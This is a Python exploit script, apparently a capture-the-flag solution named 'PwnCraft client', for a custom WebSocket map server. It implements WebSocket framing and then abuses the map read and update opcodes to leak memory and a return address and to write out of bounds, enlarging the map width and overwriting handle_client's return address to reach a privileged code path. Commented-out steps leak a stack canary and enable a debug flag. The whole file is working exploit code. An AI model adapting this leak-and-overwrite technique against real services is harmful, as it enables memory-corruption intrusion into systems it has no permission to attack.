import socket
import base64
import hashlib
import struct
import argparse
import os

VERSION = 1
CONTROL_QUERY = 0x0
CONTROL_ANSWER = 0x1

OPCODE_READ_MAP = 0x01
OPCODE_UPDATE_MAP = 0x02
OPCODE_EXIT = 0x03
OPCODE_MAP_DIMENSION = 0x04
OPCODE_ACK_UPDATE = 0x10

class ProtocolFrame:
    def __init__(self, version=VERSION, control=CONTROL_QUERY, opcode=0, payload=b''):
        self.version = version & 0x0F  # 4 bits
        self.control = control & 0x0F  # 4 bits
        self.opcode = opcode
        self.payload = payload
        self.payload_size = len(payload)

    def pack(self):
        # Compose byte0: high nibble = version, low nibble = control
        byte0 = (self.version << 4) | self.control
        # Pack payload_size as big-endian uint16
        header = struct.pack('>BBH', byte0, self.opcode, self.payload_size)
        return header + self.payload

    @classmethod
    def unpack(cls, data):
        if len(data) < 4:
            raise ValueError("Data too short to unpack ProtocolFrame header")
        byte0, opcode, payload_size = struct.unpack('>BBH', data[:4])
        version = (byte0 >> 4) & 0x0F
        control = byte0 & 0x0F
        if len(data) < 4 + payload_size:
            raise ValueError("Data too short for declared payload size")
        payload = data[4:4+payload_size]
        return cls(version, control, opcode, payload)

    def __repr__(self):
        return (f"ProtocolFrame(version={self.version}, control={self.control}, "
                f"opcode={self.opcode}, payload_size={self.payload_size}, payload={self.payload})")

def create_websocket_key():
    key = base64.b64encode(b"random_key")
    return key.decode()

def create_handshake_request(host, port, resource='/'):
    key = create_websocket_key()
    headers = (
        f"GET {resource} HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "\r\n"
    )
    return headers.encode(), key

def verify_handshake_response(response, key):
    lines = response.split(b'\r\n')
    if b"HTTP/1.1 101" not in lines[0]:
        return False

    accept_key = None
    for line in lines:
        if line.startswith(b'Sec-WebSocket-Accept:'):
            accept_key = line.split(b': ')[1].strip()

    if not accept_key:
        return False

    magic_string = key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
    expected_key = base64.b64encode(hashlib.sha1(magic_string.encode()).digest())
    return accept_key == expected_key

def connect_websocket(host, port, resource='/', sock=None):
    if not sock:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, port))
    else:
        s = sock

    request, key = create_handshake_request(host, port, resource)
    s.send(request)

    response = s.recv(4096)
    if verify_handshake_response(response, key):
        print("[+] WebSocket handshake successful!")
    else:
        print("[!] WebSocket handshake failed.")
        s.close()

    # Further communication requires encoding/decoding frames as per RFC 6455
    return s

def encode_frame(sock, message) -> bytes:
    payload = message.encode('utf-8') if isinstance(message, str) else message
    frame = bytearray()

    # Set FIN=1, opcode=1 (text)
    frame.append(0x81)

    length = len(payload)
    if length <= 125:
        # No extended payload length
        frame.append(length | 0x80)  # MASK set to 1 for client->server
    elif length < 65536:
        frame.append(126 | 0x80)
        frame.extend(struct.pack(">H", length))
    else:
        frame.append(127 | 0x80)
        frame.extend(struct.pack(">Q", length))

    # Create a masking key
    mask = os.urandom(4)
    frame.extend(mask)

    # Mask the payload data
    masked_payload = bytearray(b ^ mask[i % 4] for i, b in enumerate(payload))
    frame.extend(masked_payload)

    return sock.sendall(bytes(frame))

def decode_frame(sock) -> str | bytes:
    # Read the first 2 bytes
    first_two = sock.recv(2)
    if len(first_two) < 2:
        raise ConnectionError("Incomplete frame header")

    b1, b2 = first_two
    fin = b1 & 0x80
    opcode = b1 & 0x0f
    masked = b2 & 0x80
    payload_len = b2 & 0x7f

    if payload_len == 126:
        extended_payload_len = sock.recv(2)
        payload_len = struct.unpack(">H", extended_payload_len)[0]
    elif payload_len == 127:
        extended_payload_len = sock.recv(8)
        payload_len = struct.unpack(">Q", extended_payload_len)[0]

    if masked:
        mask = sock.recv(4)
    else:
        mask = None

    payload = bytearray()
    while len(payload) < payload_len:
        chunk = sock.recv(payload_len - len(payload))
        if not chunk:
            raise ConnectionError("Connection closed unexpectedly")
        payload.extend(chunk)

    if masked:
        decoded = bytearray(b ^ mask[i % 4] for i, b in enumerate(payload))
    else:
        decoded = payload

    if opcode == 1:  # Text frame
        return decoded.decode('utf-8')
    elif opcode == 8:  # Close frame
        raise ConnectionAbortedError("WebSocket closed by server")
    else:
        return bytes(decoded)  # For binary or other opcodes

def main():
    parser = argparse.ArgumentParser(description="PwnCraft client")
    parser.add_argument("host", help="WebSocket server hostname or IP")
    parser.add_argument("-p", "--port", type=int, default=8080, help="WebSocket server port")
    args = parser.parse_args()

    print("[+] Connecting to {}:{}".format(args.host, args.port))
    sock = connect_websocket(args.host, args.port)

    # Not needed 
    # print("[+] Leaking stack cookie")
    # encode_frame(sock, ProtocolFrame(opcode=OPCODE_READ_MAP, payload=struct.pack(">BBBB", 72, 128, 32, 16)).pack())

    # pf = ProtocolFrame.unpack(decode_frame(sock))
    # # First two bytes are size, next is the stack cookie 
    # canary, = struct.unpack("<Q", pf.payload[2:10])
    # print("[+] Got canary: 0x{:08x}".format(canary))

    print("[+] Leaking memory")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_READ_MAP, payload=struct.pack(">BBBB", 0, 20, 64, 64)).pack())

    pf = ProtocolFrame.unpack(decode_frame(sock))
    offset = 2954
    leak, = struct.unpack("<Q", pf.payload[offset:offset+8])
    print("[+] Leaked return address address: 0x{:08x}".format(leak))
    
    print("[+] Sending map dimension frame")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_MAP_DIMENSION).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))
    width, height = struct.unpack(">BB", pf.payload)
    print("[+] Map size: (width: {}, height: {})".format(width, height))

    print("[+] Requesting map")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_READ_MAP, payload=struct.pack(">BBBB", 0, 0, width, height)).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))
    for y in range(height):
        for x in range(width):
            if pf.payload[2 + y * width + x] != 0xff:
                print(' #', end='')
            else:
                print("  ", end='')
        print()

    # First increase the map width so we can reach the 'debug_mode'
    offset = 64*64 
    x = offset % width
    y = offset // width
    # New width
    width = 0x7f

    print("[+] Writing memory to increase map width")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_UPDATE_MAP, payload=struct.pack(">BBB", x, y, width)).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))
    print(pf)

    # # Enable debug mode. Offset is &debug_mode - &c
    # offset = 0x4092
    # x = offset % width
    # y = offset // width

    # print("[+] Writing memory to enable debug")
    # encode_frame(sock, ProtocolFrame(opcode=OPCODE_UPDATE_MAP, payload=struct.pack(">BBB", x, y, 0x01)).pack())
    # pf = ProtocolFrame.unpack(decode_frame(sock))
    # print(pf)

    # Offset can be found by breaking to handle_client return and compute the difference with &c
    offset = 0x1088
    x = offset % width
    y = offset // width

    print("[+] Writing memory to change return address")
    # Value we want to write is the address + 14 to call the other if statement 
    #
    #    0x00005555555553dd <+397>:	xor    esi,esi
    #    0x00005555555553df <+399>:	mov    edi,ebx
    #    0x00005555555553e1 <+401>:	call   0x555555555580 <handle_client>
    #    0x00005555555553e6 <+406>:	mov    ebp,eax                         <----- We return from here 
    #    0x00005555555553e8 <+408>:	mov    edi,ebx
    #    0x00005555555553ea <+410>:	call   0x555555555120 <close@plt>
    #    0x00005555555553ef <+415>:	jmp    0x555555555364 <main+276>
    #    0x00005555555553f4 <+420>:	mov    esi,0x1                         <----- But we change return address to here
    #    0x00005555555553f9 <+425>:	mov    edi,ebx
    #    0x00005555555553fb <+427>:	call   0x555555555580 <handle_client>
    # 
    #
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_UPDATE_MAP, payload=struct.pack(">BBB", x, y, (leak & 0xff) + 20)).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))

    print("[+] Sending exit to trigger return")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_EXIT).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))

    # At this point we have to do the handshake again 
    connect_websocket(args.host, args.port, sock=sock)

    print("[+] Sending map dimension frame")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_MAP_DIMENSION).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))
    width, height = struct.unpack(">BB", pf.payload)
    print("[+] Map size: (width: {}, height: {})".format(width, height))

    print("[+] Requesting map")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_READ_MAP, payload=struct.pack(">BBBB", 0, 0, width, height)).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))
    for y in range(height):
        for x in range(width):
            if pf.payload[2 + y * width + x] != 0xff:
                print(' #', end='')
            else:
                print("  ", end='')
        print()

    print("[+] Sending exit")
    encode_frame(sock, ProtocolFrame(opcode=OPCODE_EXIT).pack())
    pf = ProtocolFrame.unpack(decode_frame(sock))

    sock.close()


if __name__ == '__main__':
    main()
